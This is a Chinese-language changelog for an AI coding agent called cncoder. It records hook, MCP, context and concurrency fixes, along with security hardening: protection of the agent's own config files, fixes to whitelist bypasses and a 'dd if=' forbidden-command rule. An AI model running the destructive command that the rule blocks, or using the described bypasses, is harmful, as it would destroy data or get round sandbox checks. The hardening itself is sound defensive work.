- **BUG-14（中）: run_single 工具执行路径缺少 hook 检查**（`crates/cncoder-core/src/agent.rs`）：`run_single` 缺少 `check_pre_tool_use`、`check_config_protection`、`run_post_tool_use_failure` 检查，与 `step_execute` 行为不一致。修复为在工具执行前添加这三个检查。
- **BUG-15（中）: run 方法主循环缺少 agent_timeout_secs 墙钟超时**（`crates/cncoder-core/src/agent.rs`）：`run` 主循环无整体超时保护，可能无限运行。修复为在循环顶部添加 `run_start.elapsed()` 检查，超时返回 `AgentOutput::Error`。
- **BUG-16（中）: GUI list_tools 无超时，MCP 服务器无响应时无限阻塞**（`gui/src-tauri/src/lib.rs`）：`get_mcp_server_status` 中 `list_tools().await` 无超时保护。修复为添加 `tokio::time::timeout(Duration::from_secs(15), ...)` 包装，超时后 `mark_unhealthy()`。
- **BUG-17（低）: HTTP 客户端 mark_unhealthy 状态被 watchdog 误导日志覆盖**（`crates/cncoder-tools/src/mcp.rs`）：watchdog 在 `!needs_reconnect` 分支打"服务器已恢复"日志但 `healthy` 字段未更新，对 HTTP 客户端（is_alive 总是返回 true）有误导。新增 `try_recover_health()` 方法区分客户端类型：stdio 客户端进程存活即可恢复 healthy=true，HTTP 客户端保持原状避免覆盖外部 mark_unhealthy 结果。

### Fixed — 编译错误

- **E0509: cannot move out of type with Drop trait**（`crates/cncoder-core/src/agent.rs`）：添加 `impl Drop for AgentLoop` 后，3 处 `return Ok((..., self.messages))` 不能 move out `self.messages`。修复为改用 `std::mem::take(&mut self.messages)`，避免无谓 clone 同时满足 Drop 语义。

## [0.1.64] - 2026-07-15

### Added — MiMo-Code 第二轮差距提升（4 项：2 高 + 2 中）

- **H1: Hook 系统增强**（`crates/cncoder-plugins/src/hooks.rs`、`crates/cncoder-core/src/agent.rs`）：
  - 新增 `PostToolUseFailure` 独立事件，工具执行失败时触发自愈逻辑（如 MCP 重连、错误记录）
  - Hook 支持可配置 `timeout`（秒，默认 30）和 `async_run`（fire-and-forget 模式，不阻塞主流程）
  - `match_tool_name` 支持 `|` 管道符分隔的多个匹配器（兼容 Claude Code 语法）
  - `run_post_tool_use_failure` 方法在 agent.rs 中处理失败路径
- **H2: MCP 后台健康监控 + 指数退避重连**（`crates/cncoder-tools/src/mcp.rs`、`crates/cncoder-core/src/agent.rs`、`gui/src-tauri/src/lib.rs`）：
  - `McpClient` 新增 `healthy: bool` 字段，`is_healthy()` / `mark_unhealthy()` 方法
  - `health_check()` 改用指数退避重连：3 次重试，延迟 1s → 2s → 4s
  - 新增 `spawn_mcp_health_watchdog()` 函数，定期（60s）执行健康检查
  - `AgentLoop::start_mcp_health_watchdogs()` 在 `set_mcp_clients` 时自动启动 watchdog
  - `refresh_mcp_tools()` 跳过不健康服务器，避免 30s 超时等待
  - GUI `get_mcp_server_status` 返回 `healthy` 字段，不健康服务器跳过 `list_tools` 调用
- **M1: 无人值守自主模式**（`crates/cncoder-core/src/agent.rs`）：
  - `AgentLoopConfig` 新增 `autonomous_mode: bool` 配置项
  - Goal Gate 判定任务完成（Completed/Impossible）后，自主模式直接退出循环
  - `run_single` 循环添加 `agent_timeout_secs` 总超时检查（与单次推理超时解耦）
- **M2: 费用报告命令 + 跨会话聚合**（`crates/cncoder-core/src/session_store.rs`、`crates/cncoder-cli/src/main.rs`）：
  - 新增 `CostAggregate` 结构体和 `SessionStore::aggregate_costs()` 方法
  - `/cost --all` 命令支持跨会话聚合显示历史总用量（累计费用、Token、会话数）
  - `/cost`（无参数）显示当前会话用量并提示 `--all` 选项

### Fixed

- 修复 clippy `manual_pattern_char_comparison`：`matcher.split(|c| c == ',' || c == '|')` 改为 `matcher.split([',', '|'])`

### Security

- **H3: 内置配置文件保护**（`crates/cncoder-core/src/agent.rs`）：
  - 新增 `check_config_protection()` 方法，拦截 write/edit/multi_edit/bash 工具对受保护配置文件的修改
  - 受保护文件：`.mcp.json`、`.cncoder/settings.json`、`.claude/settings.json`、`.cncoder/hooks.json`、`.claude/hooks.json`、`tauri.conf.json`
  - bash 工具排除只读操作（cat/ls/type/head/tail/get-content/show-content）
  - 集成到串行和并发两个工具执行路径

## [0.1.63] - 2026-07-15

### Added — MiMo-Code 差距提升（6 项：2 高 + 3 中 + 1 低）

- **G1: Few-shot 工具调用示例**（`crates/cncoder-core/src/context.rs`）：在 `DEFAULT_SYSTEM_PROMPT` 末尾嵌入工具调用 JSON 示例章节，包含 4 个典型场景（读取编辑、搜索定位、运行命令、任务列表）和注意事项，提升模型工具选择准确率。
- **G2: Patch 归一化模糊匹配**（`crates/cncoder-tools/src/patch.rs`）：`apply_replace` 精确匹配失败后，通过 `normalize_whitespace` 归一化匹配（忽略空白/换行差异），`locate_original_segment` 将归一化偏移映射回原始文件字节区间。解决 CRLF vs LF、tab vs space 差异导致的编辑失败。
- **M3: 审批决策跨会话持久化**（`crates/cncoder-sandbox/src/permission.rs`）：新增 `PersistentApprovalRule` 结构体，保存到 `~/.cncoder/approval_rules.json`，按项目路径隔离。`check_command` 在危险模式检查后、白名单检查前匹配持久化规则。支持 `load/add/clear` 管理方法。
- **M4: MCP 健康检查与自动重连**（`crates/cncoder-tools/src/mcp.rs`、`crates/cncoder-tools/src/executor.rs`）：`StdioMcpClient` 新增 `is_process_alive()` 方法检查子进程存活；`McpClient` 新增 `is_alive()` 和 `health_check()` 方法（进程死亡时先 stop 再 start 重启）。`execute_mcp_tool` 在 `call_tool` 前添加健康检查，死亡时自动重启。
- **M5: 审计日志轮转与导出**（`crates/cncoder-sandbox/src/audit.rs`）：`AuditLogger` 新增 `max_file_bytes`（默认 10MB）字段，`flush` 时检查文件大小超阈值自动轮转（`.jsonl` → `.jsonl.1` → `.jsonl.2` → `.jsonl.3`，最多保留 3 个轮转文件）。新增 `export_json()` 和 `export_csv()` 方法支持结构化导出，`csv_escape` 处理含逗号/引号/换行符的字段。
- **L3: 工具结果缓存智能失效（mtime 校验）**（`crates/cncoder-tools/src/executor.rs`）：新增 `compute_cache_key()` 方法，对涉及文件路径的只读工具（read_file/file_info/list_directory 等）将文件/目录 mtime 纳入缓存键，文件在外部被修改后缓存自动失效。无文件路径参数的工具（grep/glob/codegraph_*）使用原有缓存键。

### Fixed — Bug 修复（8 项：3 高 + 4 中 + 1 低）

- **BUG-01（高）: 窗口关闭时 MCP 子进程泄漏**（`gui/src-tauri/src/lib.rs`）：窗口关闭确认回调未清理 MCP 子进程，导致僵尸进程。修复为在 `show` 回调中用 `tokio::spawn` 创建异步清理任务，遍历所有 MCP 客户端并 `stop()`。
- **BUG-02（高）: 临时文件写入失败时泄漏 + symlink 攻击**（`crates/cncoder-tools/src/executor.rs`）：`run_python`/`run_javascript` 写入临时文件失败时不清理已创建的文件。修复为写入失败时主动 `remove_file` 清理。`make_temp_file_path` 改用 `tempfile::Builder` 的 `O_EXCL` 安全创建。
- **BUG-03（高）: make_temp_file_path panic 风险**（`crates/cncoder-tools/src/executor.rs`）：`make_temp_file_path` 使用 `.expect()` 直接 panic。改为返回 `ToolResult<PathBuf>`，调用方用 `?` 处理错误。
- **BUG-04（中）: 流中断时保留参数被截断的 tool_call**（`crates/cncoder-core/src/agent.rs`）：流式响应中断时，tool_call 的 arguments 可能被截断为非法 JSON，仍尝试执行导致参数解析失败。修复为流中断时验证 arguments 是否为合法 JSON，丢弃参数不完整的工具调用。
- **BUG-05（中）: 工具参数 JSON 解析失败静默用空参数**（`crates/cncoder-core/src/agent.rs`）：4 处 `serde_json::from_str(...).unwrap_or_else(|e| { json!({}) })` 在解析失败时静默用空参数执行工具。改为 `match` 模式，解析失败时跳过执行并返回错误信息给模型。
- **BUG-06（中）: split_command_chain 误拆引号内操作符**（`crates/cncoder-tools/src/executor.rs`）：`split_command_chain` 未跳过单引号和双引号内的操作符，导致 `echo "a && b"` 被误拆。重写为引号感知拆分，跟踪 `quote_char: Option<char>` 状态。
- **BUG-07（低）: session_store_sqlite message_count 负值**（`crates/cncoder-core/src/session_store_sqlite.rs`）：`message_count as usize` 在 `message_count < 0` 时会发生无符号溢出。改为 `message_count.max(0) as usize`。
- **BUG-08（中）: execute_concurrent 手动 JoinHandle 泄漏**（`crates/cncoder-tools/src/executor.rs`）：`execute_concurrent` 用手动 `Vec<JoinHandle>` 管理并发任务，任务 panic 时句柄泄漏。改用 `tokio::task::JoinSet`，drop 时自动 abort 所有未完成任务，保留原始顺序。

### 验证

- cargo check --workspace: 通过
- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过

## [0.1.62] - 2026-07-15

### Added — MiMo-Code 差距提升（4 项中优先级）

- **LLM 摘要质量优化**（`crates/cncoder-core/src/context.rs`）：`compact_with_llm` 的 prompt 显式要求保留工具调用关键信息（工具名称、关键参数如文件路径/命令、执行结果摘要含成功/失败和关键输出），防止摘要丢失重要的历史工具记录。对标 MiMo-Code 的上下文压缩质量保障。
- **子代理费用上限（cost_cap）**（`crates/cncoder-core/src/subagent.rs`、`crates/cncoder-core/src/agent.rs`）：`SubagentConfig` 新增 `cost_cap: Option<f64>` 字段，子代理循环中每轮累计 `estimate_cost` 并检查上限，超限时终止子代理防止失控消耗。对标 MiMo-Code 的子代理资源隔离。`estimate_cost` 可见性从 `fn` 改为 `pub(crate) fn` 以支持子代理调用。
- **退避 jitter + cap**（`crates/cncoder-core/src/agent.rs`）：任务重试的指数退避加入 `MAX_TASK_BACKOFF_SECS`（30 秒）上限和 75%-124% 随机抖动，用纳秒时间戳作随机源避免引入 `rand` 依赖。防止 thundering herd 和固定间隔导致的重试风暴。
- **会话持久化与恢复**（`gui/src-tauri/src/lib.rs`、`gui/src/components/Layout.tsx`）：新增 `~/.cncoder/last_session.json` 记录上次活跃会话 ID。`resume_session` 和 `new_session` 自动持久化当前会话 ID；应用启动时优先使用 `get_last_session_id` 精确恢复上次会话，失败时 fallback 到按更新时间排序的列表逻辑。

### Fixed — Bug 修复（7 项：1 高 + 3 中 + 3 低）

- **Bug1（高）: 后台命令白名单绕过**（`crates/cncoder-tools/src/executor.rs`）：`run_in_background=true` 路径的 glob-to-regex 转换未使用 `regex::escape` + `^...$` 锚定，可被部分匹配绕过（如 `ls?` 匹配 `false`）。修复为与前台路径一致的安全转换逻辑。
- **Bug2（中）: uninstall_mcp_server 持全局锁跨 await**（`gui/src-tauri/src/lib.rs`）：`uninstall_mcp_server` 持全局 Mutex 期间 `.lock().await` per-client 锁，阻塞所有 MCP 操作。修复为先 clone Arc 副本释放全局锁，锁外匹配后用 `ptr_eq` 移除。
- **Bug3（中）: sandbox_check 逻辑错误**（`crates/cncoder-server/src/handlers/chat.rs`）：server-side chat handler 将工具名（如 `run_command`）当作 shell 命令传给 `check_command`，而非提取 `args.command` 中的实际命令。修复为先解析 args，仅对 `run_command` 工具检查实际命令。
- **Bug4（中）: execute_mcp_tool try_lock 误报**（`crates/cncoder-tools/src/executor.rs`）：`execute_mcp_tool` 用 `try_lock` 跳过忙碌的 MCP 服务器导致误报 ToolNotFound。修复为快路径 try_lock + 慢路径 `.lock().await` 兜底，先 clone 所有 Arc 释放全局锁。
- **Bug5（低）: 临时文件 symlink 攻击风险**（`crates/cncoder-tools/src/executor.rs`）：`run_python`/`run_js` 使用可预测的 PID+时间戳路径创建临时文件，存在 symlink 攻击风险。修复为使用 `tempfile::Builder` 的 `O_EXCL` 安全创建。`tempfile` 依赖从 `[dev-dependencies]` 提升至 `[dependencies]`。
- **Bug6（低）: install_mcp_skill Windows 反斜杠被拒**（`gui/src-tauri/src/lib.rs`）：`install_mcp_skill` 的命令字符校验未允许 Windows 路径反斜杠，导致 `C:\path\to\cmd` 被拒。修复为在 Windows 平台额外允许 `\` 字符。
- **Bug7（低）: 退避日志单位错误**（`crates/cncoder-core/src/agent.rs`）：退避日志显示 `{}秒后重试` 但实际值为毫秒且未除以 1000，造成误导。修复为 `{}ms 后重试`。

### 验证

- cargo check --workspace: 通过
- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过

## [0.1.61] - 2026-07-15

### Added — MiMo-Code 差距提升（5 项：3 高 + 2 中）

- **多层级上下文压缩（Hierarchical Summarization）**（`crates/cncoder-core/src/context.rs`）：`ContextManager` 新增 `summary_hierarchy` 分层摘要树与 `session_summary` 会话级摘要。每次 turn 压缩生成的摘要加入分层树，累积到阈值（默认 3 条）后合并提升为 session 摘要并注入后续上下文顶部，防止多次压缩后高层语义丢失。合并时每个 turn 摘要截取 500 字符、总计限制 2000 字符，使用 `truncate_str` 避免 UTF-8 边界问题。`compact_with_llm` 路径同步加入分层树；`reset()` 清空新字段。
- **Git Snapshot 检查点后端**（`crates/cncoder-core/src/checkpoint.rs`）：`Checkpoint` 结构体新增 `git_tree_hash: Option<String>` 字段。在 git 仓库中优先使用 `git stash create` 生成树对象哈希作为轻量、增量、可 diff 的快照，无需复制文件内容；`rewind` 时通过 `git checkout <hash> -- <paths>` 逐文件恢复。新增 `is_git_repo`/`create_git_snapshot`/`rewind_git_snapshot` 三个辅助方法，git 快照失败时优雅回退到文件快照。
- **Checkpoint Writer 子代理**（`crates/cncoder-core/src/checkpoint.rs`）：新增 `create_checkpoint_background()` 方法，使用 `tokio::spawn` 在后台完成文件快照 IO，主代理立即返回 checkpoint_id 不阻塞推理循环。`CheckpointCallbackWrapper::create_checkpoint_before_write()` 改用后台子代理写入。
- **资源配额管理（cost_cap / token_cap）**（`crates/cncoder-core/src/agent.rs`）：`AgentLoopConfig` 新增 `cost_cap: Option<f64>` 与 `token_cap: Option<u64>` 字段。agent 循环每轮迭代开始时检查累计费用与 token 用量，超限时发送 `AgentStreamEvent::Error` 终止提示并停止推理循环，防止失控消耗。
- **工具结果缓存（Read-Only Cache）**（`crates/cncoder-tools/src/executor.rs`）：`ToolExecutor` 新增 `result_cache` 与 `result_cache_capacity`（默认 64）。新增 `is_cacheable_read_only()` 方法覆盖 read_file/grep/glob/list_files/file_info/list_directory/codegraph_* 等只读幂等工具，按 `tool_name:args_hash` 缓存命中结果；写操作执行前清空缓存，超容量时整体清空。避免同一会话重复读取同一文件/目录。

### Fixed — Bug 修复（3 项中等）

- **Bug1: register_task 持双写锁跨 await**（`crates/cncoder-server/src/state.rs`）：`register_task` 原先在持有 `running_tasks` 和 `session_event_txs` 双写锁期间 await 调用 `repair_session_messages`（文件 IO），阻塞所有 handler。修复为锁内仅做 insert + abort + insert tx，释放锁后再调用 `repair_session_messages`。
- **Bug2: marketplace git clone 无超时**（`crates/cncoder-plugins/src/marketplace.rs`）：3 处 `git clone` 调用无超时保护，网络不通或需凭据时会无限挂起。新增 `git_clone_with_timeout()` 辅助函数，使用 `spawn()` + `kill_on_drop(true)` + `tokio::time::timeout`（120 秒）模式，超时后自动 kill 子进程并返回明确错误。同时 `MarketplaceClient::new()` 中 `unwrap_or_default()` 改为 `unwrap_or_else` 保留 reqwest 超时配置。
- **Bug3: sync_engine 同步 IO 阻塞风险**（`crates/cncoder-codegraph/src/facade.rs`）：`SyncEngine` 内部使用 `std::fs` 同步 IO，在异步上下文直接调用会阻塞 tokio 调度线程。调用方 `codegraph_tools.rs` 已有 `spawn_blocking` 包装，此处补充文档警告说明异步上下文必须通过 `spawn_blocking` 包装。

### 验证

- cargo check --workspace: 通过
- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过

## [0.1.60] - 2026-07-15

### Added — MiMo-Code 差距提升（3 项）

- **Goal Gate LLM Judge 集成**（`crates/cncoder-core/src/agent.rs`、`crates/cncoder-core/src/goal_evaluator.rs`）：将已有但未集成的 `GoalEvaluator` 接入 `goal_gate_check`。当启发式规则返回 `NeedsMoreWork` 且配置了 `goal_judge_model` 时，调用独立 LLM judge 评估任务完成度。judge 返回 `ok=true` 才允许停止，`ok=false` 时注入 `reason` 作为续写提示。LLM 调用失败时优雅降级为启发式结果。`AgentLoopConfig` 新增 `goal_judge_model: Option<String>` 字段，默认 `None`（向后兼容）。
- **Budgeted Read section-aware 读取**（`crates/cncoder-tools/src/executor.rs`）：新增 `read_budgeted_section_aware()` 函数，对 Markdown 大文件按章节（`#` header）逐步填充 token 预算。先展示结构骨架（所有 header），再逐节填充内容直到预算耗尽，追加 offset hint 告知 agent 读取剩余内容。替代原先的粗暴截断，保留文件结构信息。
- **Loop Reminders 增强**（`crates/cncoder-core/src/agent.rs`）：自主循环提醒增加"上方的工具结果是自主循环中的真实历史记录"提示，帮助模型区分真实工具结果与示例，对标 MiMo-Code 的 `toolResultContinueReminder`。

### Fixed — Bug 修复（5 项）

- **Bug1: repair_orphan_tool_calls 累积 HashSet**（`crates/cncoder-server/src/handlers/chat.rs`）：`repair_orphan_tool_calls` 从累积 HashSet 改为活跃集合模式，与 agent.rs 的 `repair_unpaired_tool_calls` 保持一致。防止 `tool_call_id` 复用时遗漏补占位消息导致 API 400 错误。
- **Bug2: repair_session_messages 累积 HashSet**（`crates/cncoder-server/src/state.rs`）：同 Bug1，`repair_session_messages` 也从累积 HashSet 改为活跃集合模式。
- **Bug3: uninstall_mcp_server try_lock 跳过忙碌服务器**（`gui/src-tauri/src/lib.rs`）：`try_lock()` 改为 `.lock().await`，确保正忙的 MCP 服务器不会被误判为不存在而跳过卸载。
- **Bug4: reload_mcp_servers try_lock 工具注销不完整**（`gui/src-tauri/src/lib.rs`）：先 drain 所有 Arc 副本释放全局锁，再逐个 `.lock().await` 收集服务器名称，确保所有工具被正确注销。
- **Bug5: glob-to-regex 白名单绕过**（`crates/cncoder-tools/src/executor.rs`）：命令白名单的 glob 转 regex 时先 `regex::escape()` 转义元字符，再用 `^...$` 锚定全串匹配，防止 `ls?` 匹配 `false` 等白名单绕过。

### 验证

- cargo check --workspace: 通过
- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过

## [0.1.59] - 2026-07-15

### Fixed — 数据完整性与资源安全修复（11 项）

#### 高优先级（H1-H4）

- **H1: GUI checkpoint 读锁跨 await 持有**（`gui/src-tauri/src/lib.rs`）：4 处 checkpoint 操作（diff_with_current/diff_checkpoints/rewind_checkpoint/rewind_last_checkpoint）改为先 clone callback 再 drop 读锁，避免 `checkpoint_callback` 读锁跨 `manager.rewind().await` 持有阻塞写者。
- **H2: save_chat_history 并发覆盖**（`crates/cncoder-server/src/state.rs`、`crates/cncoder-server/src/handlers/chat.rs`、`crates/cncoder-server/src/main.rs`）：`AppState` 新增 `session_save_locks`（per-session `Mutex`）和 `get_save_lock` 方法；`save_chat_history` 调用前获取 per-session 锁串行化同一会话的 load-save 操作，防止并发推理任务交替保存导致消息丢失。
- **H3: SSE 断连后孤立 tool_calls**（`crates/cncoder-server/src/handlers/chat.rs`）：break 前调用 `repair_orphan_tool_calls` 为缺少 tool_result 的 assistant(tool_calls) 补占位 failure 消息，避免下次请求 API 400 错误。
- **H4: register_task abort 后修复配对**（`crates/cncoder-server/src/state.rs`）：`register_task` 中 abort 旧任务后调用 `repair_session_messages` 加载会话消息并修复配对，防止中断的推理留下不完整消息序列。

#### 中优先级（M1-M12）

- **M1: list_subagents/cancel_subagent 读锁跨 await**（`gui/src-tauri/src/lib.rs`）：clone `Arc<SubagentManager>` 后释放外层读锁再 await。
- **M2: subagent.rs Fork select! 缺 biased**（`crates/cncoder-core/src/subagent.rs`）：Fork 模式 `tokio::select!` 添加 `biased`，取消信号前置。
- **M3: Tauri 窗口关闭不 abort 推理任务**（`gui/src-tauri/src/lib.rs`）：窗口关闭确认回调中先 abort `agent_handle` 再 destroy 窗口，避免任务在窗口销毁后继续运行导致半写入文件。
- **M4: cncoder-server 缺 graceful shutdown**（`crates/cncoder-server/src/main.rs`）：添加 `with_graceful_shutdown`，Ctrl+C 信号触发时 abort 所有运行中推理任务并发送 SSE Error 事件。
- **M5: dev_data.rs 除零 NaN**（`crates/cncoder-core/src/dev_data.rs`）：`avg_duration` 计算增加 `total > 0` 检查，避免除零产生 NaN。
- **M6: grep_search exit_code.unwrap_or(0) 掩盖信号终止**（`crates/cncoder-tools/src/executor.rs`）：`unwrap_or(0)` 改为 `unwrap_or(-1)`，进程被信号终止时不误判为成功。
- **M7: force_compact_context 硬截断后孤立 tool 消息**（`crates/cncoder-core/src/agent.rs`）：Checkpoint Rebuild 硬截断后调用 `repair_unpaired_tool_calls` 修复配对，避免截断掉 assistant(tool_calls) 后留下孤立 tool 消息。
- **M8: atomic_write 临时文件残留**（`crates/cncoder-core/src/session_store.rs`）：rename 失败时 `remove_file` 清理临时文件，避免残留。
- **M10: .mcp.json 解析失败静默重置**（`crates/cncoder-cli/src/main.rs`）：解析失败时备份原文件至 `.json.bak` 并警告用户，而非静默重置为空配置覆盖原文件。
- **M11: os_sandbox.rs 32 位溢出**（`crates/cncoder-sandbox/src/os_sandbox.rs`）：`(mem_mb as usize) * 1024 * 1024` 改用 `saturating_mul` 防止 32 位平台大内存值溢出。
- **M12: GUI Arc::get_mut 脆弱**（`gui/src-tauri/src/lib.rs`）：移除 `Arc::get_mut`，直接调用 `executor.set_mcp_clients()`。

### 验证

- cargo check --workspace: 通过
- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过

## [0.1.58] - 2026-07-15

### Fixed — 并发安全与资源泄漏修复（9 项）

- **P1: plan_mode Arc::get_mut 静默失败**（`crates/cncoder-tools/src/types.rs`）：`ToolContext.plan_mode` 从 `bool` 改为 `Arc<RwLock<bool>>`，TUI/REPL 切换 Plan 模式时直接通过 `write()` 更新，避免 `Arc::get_mut` 在引用计数 > 1 时静默失败导致 plan_mode 无法同步到执行器。所有初始化站点和读写站点同步更新（含 20+ 个文件）。
- **P2: select! 缺少 biased 导致取消信号延迟**（`crates/cncoder-core/src/agent.rs`、`crates/cncoder-tools/src/mcp.rs`、`crates/cncoder-core/src/subagent.rs`）：4 处 `tokio::select!` 添加 `biased` 关键字并将 `cancellation_token.cancelled()` 分支前置，确保取消信号在并发等待时被优先轮询，避免审批等待或 MCP 调用阻塞取消。
- **P3: snip_compact_if_needed 死代码 bug**（`crates/cncoder-core/src/context.rs`）：`msg.role != "tool"` 条件中 `msg` 已知是 `"tool"` 角色（永远为 false），改为 `prev.role != "tool"` 正确检查前一条消息角色，在遇到非 tool 非 assistant 消息时停止回溯。
- **P4: compact() split point 不检查 tool_calls/tool_result 配对**（`crates/cncoder-core/src/context.rs`）：`compact()` 分割点新增配对检查逻辑，若 `recent` 段以 `tool` 消息开头则向前查找对应的 `assistant(tool_calls)` 并将分界点移到 assistant 之前，避免 API 400 错误（tool message without preceding assistant tool_calls）。
- **P6: sandbox_guard 读锁跨 await 持有**（`crates/cncoder-server/src/handlers/chat.rs`）：沙箱权限检查改为先取出 `check_command` 结果再 drop 读锁，避免 `sandbox_guard` 读锁跨 `tx.send().await` 持有阻塞写者。
- **P7: Server cancel_task 不发送终止事件**（`crates/cncoder-server/src/state.rs`、`crates/cncoder-server/src/handlers/chat.rs`、`crates/cncoder-server/src/main.rs`）：`AppState` 新增 `session_event_txs` 字段存储各会话的 SSE sender；`cancel_task` 在 abort 前先发送 `SseEvent::Error` 事件让客户端得知任务被取消；`register_task` 签名新增 `event_tx` 参数；新增 `unregister_task` 方法在任务正常完成后清理。
- **P8: TUI inference_task 退出时未 abort**（`crates/cncoder-cli/src/tui.rs`）：新增 `abort_inference_task()` 方法，在 TUI 退出时调用，中止未完成的后台推理任务，避免任务在终端恢复后继续运行。
- **P9: executor.rs strip_prefix unwrap panic**（`crates/cncoder-tools/src/executor.rs`）：`strip_prefix(base).unwrap()` 改为 `unwrap_or(&path)` 兜底，防止符号链接等场景下 `strip_prefix` 失败导致 panic。
- **P5: plugin_runtime 读锁跨 await（已知限制）**（`crates/cncoder-server/src/handlers/chat.rs`）：因 `PluginRuntime` 未实现 `Clone`，无法通过 clone 释放读锁，添加注释说明影响可接受（plugin_runtime 写操作极少，仅热重载配置时）。

### 验证

- cargo check --workspace: 通过
- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过（含集成测试）

## [0.1.57] - 2026-07-15

### Fixed — 6 项遗留并发与算术安全修复

- MCP 客户端锁跨 await 持有：clone Arc 后立即释放 RwLockReadGuard（executor.rs）
- Arc::get_mut 静默失败：ToolContext 的 checkpoint_callback/mcp_clients/output_callback 改为 `Arc<RwLock<Option<...>>>`，set_mcp_clients 改用 `&self`
- WaitingApproval 状态未检查 cancellation_token：AgentLoop 新增 cancellation_token 字段，审批等待使用 `tokio::select! { biased; }`
- days_from_civil 溢出：使用 i64 中间计算和 checked_mul/checked_add/checked_sub（provider.rs）
- TUI stop_inference 先 cancel 再 abort

## [0.1.56] - 2026-07-15

### Fixed — 6 项消息序列与进程安全修复

- UTF-8 字符边界截断：上下文压缩时按字符边界安全截断
- Fork 模式超时：Job Object terminate_tree 回收整个进程树
- 路径检查：canonicalize 防止符号链接逃逸
- worker_command 命令注入防护
- 版本号统一（Cargo.toml/package.json/tauri.conf.json）
- 孤立 tool_calls 清理：repair_unpaired_tool_calls 使用活跃集合跟踪 tool_call_id

## [0.1.50] - 2026-07-14

### Fixed — GUI 交互体验与权限策略一致性

- **文件树自动刷新**（`gui/src/components/FileTree.tsx`）：监听 `agent-event` 事件，当 `write_file` / `edit_file` / `create_dir` / `delete_file` / `move_file` / `copy_file` 工具调用完成后自动刷新左侧文件树；新增标题栏刷新按钮与右键菜单「刷新」项；300ms 防抖避免连续文件操作触发多次刷新。
- **修复聊天记录被清空**（`gui/src/components/ChatPanel.tsx`）：加载历史会话时检查 `activeSessionId`，若目标会话已经是当前激活会话则直接通知父组件完成，避免重复调用 `agent.clearEvents()` 和重置 `processedEventCountRef`，防止文件树刷新、面板重渲染等无关操作清空右侧聊天记录。
- **修复 HTML 文件持续 loading**（`gui/src/components/Editor.tsx`）：为 Monaco `Editor` 和 `DiffEditor` 组件添加 `path` 属性，使其能根据文件路径正确推断语言服务，解决 HTML 文件中间区域一直显示 loading 的问题。
- **全权模式权限策略生效**（`crates/cncoder-core/src/agent.rs`）：`step_decide` 阶段根据 `config.permission_mode == "full"` 判断，全权模式下自动跳过项目内文件操作的 `PermissionRequired` 弹窗，仅保留 Plan Mode 只读保护；同时 `load_trusted_tools` 将信任工具同步到 `runtime_overrides`，避免跨会话白名单失效。
- **完整对话历史保存**（`crates/cncoder-server/src/handlers/chat.rs`）：`save_chat_history` 改为整体替换消息列表并记录本轮使用模型，避免丢失工具调用循环中的中间上下文。

### 验证

- Clippy: 0 warnings (`-D warnings`)
- Rust tests: 全部通过
- TypeScript: 0 errors
- Vitest: 全部通过

## [0.1.33] - 2026-07-12

### 新增
- LLM 配置显式保存按钮：保存时自动测试连接，连接成功才保存，失败则提示
- 统一 Toast 消息通知系统（success/error/info/warning 四种类型，不同图标）
- 集成 9 个 awesome-codex-skills 技能（create-plan/codebase-migrate/changelog-generator/gh-address-comments/gh-fix-ci/webapp-testing/mcp-builder/sentry-triage/skill-creator）
- 新增 test_connection Tauri 命令：支持 LLM 配置连接测试

### 修复
- 清理 75GB 临时文件（target/debug/ 及 22 个日志文件），磁盘占用降至正常
- 修复文件列表加载失败：validate_path_within_root 现在支持项目根目录内的绝对路径
- 放宽开发测试期权限：审批阈值提升至 Dangerous 级别，沙箱白名单扩展（pnpm/yarn/npx/pip/rustc/rustfmt/clippy/tsc/eslint/prettier/vitest/jest/pytest/go/docker 等）
- 修复 "dd" 子串匹配误杀 cargo add / git add（forbidden_commands 改为 "dd if="）
- 修复后台命令 run_in_background 绕过白名单检查
- 修复 save_chat_history 非原子写入（改用 SessionStore.save_data 原子写入）
- 修复 CORS 预检请求被 auth_middleware 拦截（OPTIONS 放行 + CORS 添加 OPTIONS 方法）
- 修复 Anthropic 非流式响应仅提取首个 text 块（改为提取全部 text 块并拼接）

### 质量门禁
- Clippy: 0 warnings (-D warnings)
- Rust tests: 505 passed, 0 failed
- TypeScript (tsc): 0 errors
- Vitest: 144/144 passed

## [0.1.32] - 2026-07-11

### Fixed — Rust 核心锁/IO、前端稳定性、Server 安全校验

- **修复 Rust 核心锁跨 await 与同步 IO 阻塞**（`cncoder-core`）：
  - `CheckpointManager` 改为内部可变性（`Mutex<Vec<CheckpointMeta>>`），所有方法从 `&mut self` 改为 `&self`
  - `EditTransactionManager` 移除外部 `tokio::sync::Mutex`，直接持有 `Arc<CheckpointManager>`
  - 文件/索引保存改为 `tokio::fs` 异步操作，避免异步运行时阻塞
  - `agent.rs` 持久记忆注入改为读锁调用，适配新的检查点接口
- **修复前端组件卸载后 setState 与异步竞态**（`gui/src`）：为 `AgentViewPanel`、`Dashboard`、`DiffViewer`、`GitPanel`、`Layout`、`MemoryPanel`、`PluginManager`、`SearchPanel`、`SymbolSearch`、`SessionHistory`、`Settings`、`TaskTreeView`、`ChatPanel`、`useTerminal`、`useSessions` 等组件/Hooks 增加 `isMountedRef` 挂载守卫与请求序列号
- **修复 Server 认证侧信道**（`cncoder-server/src/main.rs`）：使用 `subtle` crate 的 `ConstantTimeEq` 进行常量时间字符串比较，消除时序攻击风险
- **修复模型名校验**（`cncoder-server/src/handlers/models.rs`、`chat.rs`）：在模型切换与对话接口增加非空检查、安全字符校验（字母/数字/`_` `-` `.` `:` `/`）以及已注册提供商可用列表存在性校验，防止注入与无效模型调用
- **新增错误码**（`cncoder-server/src/error.rs`）：`INVALID_MODEL`、`INVALID_PROVIDER` 返回 `400 Bad Request`

### 验证

- Clippy: 0 warnings (`-D warnings`，需 `CARGO_INCREMENTAL=0` 绕过 rustc 1.96 增量编译 ICE)
- Rust tests: 全部通过
- TypeScript: 0 errors
- Vitest: 144/144 passed

## [0.1.31] - 2026-07-11

### Fixed — 交互输入框、Git 面板、自定义模型配置、项目根目录持久化

- **修复 Rust 后端编译错误**（`gui/src-tauri/src/lib.rs`）：补齐 `OpenAiProvider` 导入，新增 `provider_type_for_name` 与 `build_provider_config` 关联函数，解决自定义/本地模型提供商配置变更后路由器重建失败的编译错误
